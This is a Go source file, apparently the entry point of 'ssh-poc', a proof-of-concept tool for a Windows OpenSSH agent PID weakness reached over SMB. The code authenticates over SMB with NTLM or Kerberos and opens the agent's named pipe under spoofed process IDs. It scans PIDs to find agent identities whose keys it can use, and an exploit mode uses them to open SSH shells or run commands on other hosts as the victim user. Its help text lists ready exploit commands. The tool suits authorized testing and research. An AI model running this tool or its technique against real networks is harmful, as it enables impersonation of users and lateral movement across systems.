package main

import (
	"bufio"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"net"
	"os"
	"os/exec"
	"strings"
	"sync"
	"time"

	kerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"github.com/TheManticoreProject/Manticore/network/tcp"
	"github.com/TheManticoreProject/Manticore/windows/credentials"
	"golang.org/x/term"
)

const pipeName = "openssh-ssh-agent"

const helpText = `ssh-poc checks and exercises the Windows OpenSSH agent PID issue over SMB.

Usage
  ssh-poc analyze CREDENTIAL (--host HOST | --hosts FILE) [OPTIONS]
  ssh-poc exploit CREDENTIAL --host HOST --target-host HOST --pid PID [OPTIONS]

Examples
  ssh-poc analyze 'LAB\testuser:your-password' --host labhost.example.test
  ssh-poc analyze 'LAB\testuser:your-password' --hosts hosts.txt
  ssh-poc analyze 'LAB\testuser:your-password' --host labhost.example.test --find-users --debug
  ssh-poc analyze 'EXAMPLE.TEST\testuser:your-password' --host labhost.example.test \
    --auth kerberos --kdc dc.example.test
  KRB5CCNAME=FILE:/path/to/user.ccache ssh-poc analyze 'EXAMPLE.TEST\testuser' \
    --host labhost.example.test --auth kerberos --kdc dc.example.test
  ssh-poc exploit 'LAB\testuser:your-password' --host labhost.example.test \
    --target-host sshserver.example.test --pid 4200 --command whoami
  ssh-poc exploit 'LAB\testuser:your-password' --host labhost.example.test \
    --target-host sshserver.example.test --pid 4200 --ssh-user 'LAB\victim'

Analysis
  By default, open the agent pipe once using PID 4 to check remote access.
  --find-users        Also search PIDs for accessible agent identities.
  --scan-pids RANGE   With --find-users, search START-END in steps of four
                      (default 4-10000).
                      User names come from accessible agent-key comments.
                      With --debug, findings appear immediately and progress is shown
                      every five seconds. Results include exploit commands.

Exploit
  --target-host HOST  Required SSH destination.
  --pid PID           Required Windows process ID on --host.
  --ssh-user USER     Override the username inferred from the selected agent's key comments.
  --ssh-port PORT     SSH destination port (default 22).
  --command COMMAND   Run one command instead of opening an interactive shell.
  --host-key SHA256    Expected SSH host-key fingerprint. When omitted, print and accept it.

Targets (choose one)
  --host HOST         Windows SMB host providing the agent pipe.
  --hosts FILE        Check one host per line. Blank lines and # comments are ignored.
                      A failed check does not stop the batch.
  --ns SERVER         DNS server, optionally SERVER:PORT (default port 53).
                      Kerberos defaults to --kdc as its DNS server.
  --socks URL         SOCKS5 proxy: socks5://[USER:PASS@]HOST:PORT or socks5h://...
                      socks5 resolves destination names here; socks5h lets the proxy resolve.
                      SMB, SSH, Kerberos and DNS use the proxy. Kerberos/DNS use TCP.

Authentication
  CREDENTIAL          Required 'DOMAIN\user:password' before the flags. Quote the whole value.
                      With Kerberos, omit :password to use the TGT in KRB5CCNAME.
                      FILE: caches and bare cache-file paths are supported.
  --auth MODE         ntlm (default) or kerberos.
  --kdc HOST          Required only with --auth kerberos.
                      Kerberos requires a hostname for --host; IP targets are rejected.

Output
  --debug             Show detailed analysis steps, errors, users and exploit commands.
                      Default analysis output is vulnerable or not vulnerable per host.
  --json              Emit one JSON object per target.
                      Status markers are colored in terminals. Set NO_COLOR=1 to disable.
  --timeout DURATION  Timeout per target (default 3m). Interactive shells have no
                      time limit after the SSH session opens.
  -h, --help          Show this help.

  [*] In progress    [+] Success    [-] Failure
  Exit status        0 all checks passed, 1 any check failed, 2 invalid invocation.
`

type request struct {
	Host, Auth, Domain, Username, Password, KDC string
	NameServer, Socks                           string
	CCache                                      string
	PID                                         uint32
	SSHUser, SSHHost, Command, HostKey          string
	SSHPort                                     int
	ScanStart, ScanEnd                          uint32
	FindUsers                                   bool
}

type result struct {
	Host           string           `json:"host"`
	Auth           string           `json:"auth"`
	Pipe           string           `json:"pipe"`
	Stage          string           `json:"stage"`
	Status         string           `json:"status"`
	Error          string           `json:"error,omitempty"`
	PipeAccessible bool             `json:"pipe_accessible"`
	Users          []accessibleUser `json:"users,omitempty"`
	Scanned        uint64           `json:"scanned,omitempty"`
	Total          uint64           `json:"total,omitempty"`
}

func connectAgentSession(req request, res *result, progress func(string)) (client *smb.Client, err error) {
	spn := ""
	if req.Auth == "kerberos" {
		res.Stage = "target"
		name, err := kerberosTargetName(req.Host)
		if err != nil {
			return nil, err
		}
		spn = "cifs/" + name
	}
	res.Stage = "credentials"
	creds, err := credentials.NewCredentials(req.Domain, req.Username, req.Password, "")
	if err != nil {
		return nil, err
	}
	res.Stage = "resolve"
	resolver, err := resolverFor(req)
	if err != nil {
		return nil, err
	}
	destination := req.Host
	var targetIP net.IP
	if remoteSOCKSDNS(req) {
		progress(fmt.Sprintf("[*] Using SOCKS proxy to resolve %s", displayHost(req.Host)))
	} else {
		progress(fmt.Sprintf("[*] Resolving %s", displayHost(req.Host)))
		address, err := resolveHost(resolver, req.Host)
		if err != nil {
			return nil, err
		}
		targetIP = address.IP
		destination = address.IP.String()
		progress(fmt.Sprintf("[+] Resolved %s to %s", displayHost(req.Host), address.IP))
	}
	var kerberosClient *kerberos.KerberosClient
	if req.Auth == "kerberos" {
		kerberosClient, err = prepareKerberos(req, resolver, spn, res, progress)
		if err != nil {
			return nil, err
		}
	}
	res.Stage = "smb_connect"
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	socket, err := dialTarget(ctx, req, resolver, "tcp", net.JoinHostPort(destination, "445"))
	if err != nil {
		return nil, err
	}
	client = smb.NewFromTransport(tcp.NewTCPTransportFromConn(socket), targetIP, 445)
	client.ServerName = req.Host
	client.ProcessID = req.PID
	if client.ProcessID == 0 {
		client.ProcessID = 4
	}
	client.Transport.SetTimeout(5 * time.Second)
	defer func() {
		if err != nil {
			client.Disconnect()
		}
	}()
	if err = client.Negotiate(); err != nil {
		return client, err
	}
	res.Stage = "authenticate"
	account := displayIdentity(req.Domain + `\` + req.Username)
	if kerberosClient != nil {
		account = displayIdentity(kerberosClient.Realm() + `\` + kerberosClient.Username())
	}
	progress(fmt.Sprintf("[*] Authenticating to SMB %s as %s", displayHost(req.Host), account))
	switch req.Auth {
	case "ntlm":
		err = client.SessionSetup(creds)
	case "kerberos":
		err = client.SessionSetupKerberosWithClient(kerberosClient, spn)
	default:
		err = fmt.Errorf("unsupported authentication mode %q", req.Auth)
	}
	if err != nil {
		return client, err
	}
	progress("authenticated")
	res.Stage = "ipc_tree_connect"
	if err = client.TreeConnect("IPC$"); err != nil {
		return client, err
	}
	return client, nil
}

func closeAgentSession(client *smb.Client) {
	client.TreeDisconnect()
	client.Logoff()
	client.Disconnect()
}

func probeConnected(req request, res *result, client *smb.Client, progress func(string), scanProgress func(scanUpdate)) error {
	res.Stage = "pipe_open"
	client.ProcessID = 4
	handle, err := openAgent(client)
	if err != nil {
		return err
	}
	res.PipeAccessible = true
	progress("pipe_opened")
	if err := client.CloseFile(handle); err != nil {
		return err
	}
	if !req.FindUsers {
		return nil
	}
	res.Stage = "accessible_users"
	progress("accessible_users")
	res.Users, err = scanUsers(req, client, func(update scanUpdate) {
		res.Scanned, res.Total = update.Done, update.Total
		scanProgress(update)
	})
	return err
}

func probe(req request, res *result, progress func(string), scanProgress func(scanUpdate)) error {
	client, err := connectAgentSession(req, res, progress)
	if err != nil {
		return err
	}
	defer closeAgentSession(client)
	return probeConnected(req, res, client, progress, scanProgress)
}

func run(args []string) int {
	var req request
	exploit := len(args) > 0 && args[0] == "exploit"
	var credential string
	if len(args) > 0 && (args[0] == "analyze" || exploit) {
		args = args[1:]
		if len(args) > 0 && !strings.HasPrefix(args[0], "-") {
			credential, args = args[0], args[1:]
		}
	}
	if len(args) == 0 || (len(args) == 1 && (args[0] == "-h" || args[0] == "--help")) {
		fmt.Print(helpText)
		return 0
	}
	options := flag.NewFlagSet("ssh-poc analyze", flag.ContinueOnError)
	options.Usage = func() {
		fmt.Fprint(options.Output(), helpText)
	}
	options.StringVar(&req.Host, "host", "", "Windows server DNS name or IP address")
	options.StringVar(&req.NameServer, "ns", "", "DNS server (Kerberos defaults to the KDC)")
	options.StringVar(&req.Socks, "socks", "", "SOCKS5 or SOCKS5h proxy URL")
	hostFile := options.String("hosts", "", "file with one target per line")
	options.StringVar(&req.Auth, "auth", "ntlm", "ntlm or kerberos")
	options.StringVar(&req.KDC, "kdc", "", "KDC hostname or IP address for Kerberos")
	pid := options.Uint("pid", 0, "target Windows process ID")
	options.StringVar(&req.SSHUser, "ssh-user", "", "SSH login account")
	options.StringVar(&req.SSHHost, "target-host", "", "required SSH destination")
	options.StringVar(&req.SSHHost, "ssh-host", "", "alias for --target-host")
	options.IntVar(&req.SSHPort, "ssh-port", 22, "SSH destination port")
	options.StringVar(&req.Command, "command", "", "run a command instead of an interactive shell")
	options.StringVar(&req.HostKey, "host-key", "", "expected SHA256 SSH host-key fingerprint")
	options.BoolVar(&req.FindUsers, "find-users", false, "scan PIDs for accessible agent identities")
	scanRange := options.String("scan-pids", "4-10000", "inclusive Windows PID range")
	timeout := options.Duration("timeout", 3*time.Minute, "timeout per target")
	jsonOutput := options.Bool("json", false, "emit one JSON result per target")
	debugOutput := options.Bool("debug", false, "show detailed analysis output")
	if err := options.Parse(args); err != nil {
		if err == flag.ErrHelp {
			return 0
		}
		return 2
	}

	if options.NArg() != 0 || (req.Host == "") == (*hostFile == "") ||
		(req.Auth != "ntlm" && req.Auth != "kerberos") || *timeout <= 0 {
		errorln("[-] Use --host or --hosts, --auth ntlm|kerberos, and a positive timeout. See --help.")
		return 2
	}
	if req.Auth == "kerberos" && req.Host != "" {
		if _, err := kerberosTargetName(req.Host); err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	if req.Auth == "kerberos" && req.KDC == "" {
		errorln("[-] --auth kerberos requires --kdc HOST.")
		return 2
	}
	if _, err := parseSocks(req.Socks); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	if _, err := dnsServerAddress(req); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	if exploit && (*hostFile != "" || req.SSHHost == "" || *pid == 0 || uint64(*pid) > 0xffffffff || req.SSHPort < 1 || req.SSHPort > 65535 || *jsonOutput) {
		errorln("[-] exploit requires --host, --target-host and --pid. Use terminal output.")
		return 2
	}
	provided := make(map[string]bool)
	options.Visit(func(option *flag.Flag) {
		provided[option.Name] = true
	})
	if err := configureAnalysis(&req, exploit, *scanRange, provided); err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	account, password, _ := strings.Cut(credential, ":")
	domain, username, hasDomain := strings.Cut(account, `\`)
	if !hasDomain || domain == "" || username == "" {
		errorln("[-] Provide the positional credential as 'DOMAIN\\user:password' before the flags.")
		return 2
	}
	req.Domain, req.Username, req.Password = domain, username, password
	if req.Password == "" {
		if req.Auth != "kerberos" {
			errorln("[-] NTLM requires 'DOMAIN\\user:password'.")
			return 2
		}
		var err error
		req.CCache, err = kerberosCachePath(os.Getenv("KRB5CCNAME"))
		if err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	if exploit {
		req.PID = uint32(*pid)
		if req.Command == "" && !term.IsTerminal(int(os.Stdin.Fd())) {
			errorln("[-] Interactive shell requires a terminal. Use --command for noninteractive execution.")
			return 2
		}
		var deadlineMu sync.Mutex
		shellStarted := false
		deadline := time.AfterFunc(*timeout, func() {
			deadlineMu.Lock()
			defer deadlineMu.Unlock()
			if shellStarted {
				return
			}
			errorf("[-] Exploit exceeded %s\n", *timeout)
			os.Exit(1)
		})
		defer deadline.Stop()
		onShellStarted := func() {
			deadlineMu.Lock()
			defer deadlineMu.Unlock()
			shellStarted = true
			deadline.Stop()
		}
		if err := exploitSSH(req, *timeout, onShellStarted); err != nil {
			errorf("[-] %v\n", err)
			return 1
		}
		return 0
	}
	hosts := []string{req.Host}
	if *hostFile != "" {
		var err error
		hosts, err = readHosts(*hostFile)
		if err != nil {
			errorf("[-] %v\n", err)
			return 2
		}
	}
	executable, err := os.Executable()
	if err != nil {
		errorf("[-] %v\n", err)
		return 2
	}
	exit := 0
	for i, host := range hosts {
		req.Host = host
		if *debugOutput && !*jsonOutput {
			if i > 0 {
				fmt.Println()
			}
			printReview(req)
		}
		res := runTarget(executable, req, *timeout, *debugOutput && !*jsonOutput)
		if *jsonOutput {
			if err := json.NewEncoder(os.Stdout).Encode(res); err != nil {
				return 2
			}
		} else {
			if *debugOutput {
				printResult(res)
			}
			statusln(vulnerabilityResult(res))
			if *debugOutput {
				printVulnerableUsers(req, res.Users, credential, os.Args[0], *timeout, provided)
			}
		}
		if res.Status != "opened" {
			exit = 1
		}
	}
	return exit
}

func readHosts(path string) ([]string, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var hosts []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line, _, _ := strings.Cut(scanner.Text(), "#")
		if host := strings.TrimSpace(line); host != "" {
			hosts = append(hosts, host)
		}
	}
	if err := scanner.Err(); err != nil {
		return nil, err
	}
	if len(hosts) == 0 {
		return nil, fmt.Errorf("no targets in %s", path)
	}
	return hosts, nil
}

// A child process gives each target a firm deadline, including Kerberos I/O.
// Credentials are passed through stdin, not copied to the child's arguments.
type probeEvent struct {
	Progress string
	Scan     *scanUpdate
	Result   *result
}

func runTarget(executable string, req request, timeout time.Duration, progress bool) result {
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName, Stage: "credentials", Status: "failed"}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, executable, "--probe-worker")
	input, err := json.Marshal(req)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	cmd.Stdin = strings.NewReader(string(input))
	output, err := cmd.StdoutPipe()
	if err == nil {
		err = cmd.Start()
	}
	if err != nil {
		res.Stage, res.Error = "worker", err.Error()
		return res
	}
	decoder := json.NewDecoder(output)
	var report *result
	seen := map[string]bool{}
	lastScanReport := time.Now()
	for {
		var event probeEvent
		if err = decoder.Decode(&event); err != nil {
			break
		}
		if event.Progress == "pipe_opened" {
			res.PipeAccessible = true
		}
		if event.Progress != "" && progress {
			printProgress(event.Progress)
		}
		if update := event.Scan; update != nil {
			res.Users, res.Scanned, res.Total = update.Users, update.Done, update.Total
			if progress {
				if update.Done == 0 || update.Done == update.Total || time.Since(lastScanReport) >= 5*time.Second {
					statusf("[*] PID scan %d/%d", update.Done, update.Total)
					if update.Done != 0 {
						fmt.Printf(" (last PID %d)", update.PID)
					}
					fmt.Println()
					lastScanReport = time.Now()
				}
				for _, user := range update.Users {
					name := strings.ToLower(user.Name)
					if !seen[name] {
						statusf("[+] %s\n", impersonationResult(user))
						seen[name] = true
					}
				}
			}
		}
		if event.Result != nil {
			report = event.Result
		}
	}
	waitErr := cmd.Wait()
	if report != nil {
		return *report
	}
	if ctx.Err() != nil {
		res.Stage, res.Error = "timeout", fmt.Sprintf("check exceeded %s", timeout)
		if res.Total != 0 {
			res.Error += fmt.Sprintf(" after %d/%d PID probes; increase --timeout to finish the range", res.Scanned, res.Total)
		}
	} else if waitErr != nil {
		res.Stage, res.Error = "worker", waitErr.Error()
	} else {
		res.Stage, res.Error = "worker", "no result returned"
	}
	return res
}

func printResult(res result) {
	if res.Status == "opened" {
		if res.Stage == "accessible_users" && len(res.Users) == 0 {
			statusln("[-] No accessible agent users found")
		}
		return
	}
	switch res.Stage {
	case "authenticate":
		statusf("[-] Authentication failed: %s\n", res.Error)
	case "pipe_open":
		detail := strings.ToLower(res.Error)
		if strings.Contains(detail, "0xc0000034") || strings.Contains(detail, "0xc000000f") {
			statusf("[-] Named pipe does not exist: %s\n", res.Pipe)
		} else {
			statusf("[-] Named pipe open failed: %s\n", res.Error)
		}
	default:
		statusf("[-] %s: %s\n", strings.ReplaceAll(res.Stage, "_", " "), res.Error)
	}
}

func worker() int {
	var req request
	if err := json.NewDecoder(os.Stdin).Decode(&req); err != nil {
		return 2
	}
	encoder := json.NewEncoder(os.Stdout)
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName, Status: "opened"}
	if err := probe(req, &res, func(stage string) { _ = encoder.Encode(probeEvent{Progress: stage}) }, func(update scanUpdate) { _ = encoder.Encode(probeEvent{Scan: &update}) }); err != nil {
		res.Status, res.Error = "failed", err.Error()
	}
	if err := encoder.Encode(probeEvent{Result: &res}); err != nil {
		return 2
	}
	return 0
}

func main() {
	if len(os.Args) == 2 && os.Args[1] == "--probe-worker" {
		os.Exit(worker())
	}
	os.Exit(run(os.Args[1:]))
}
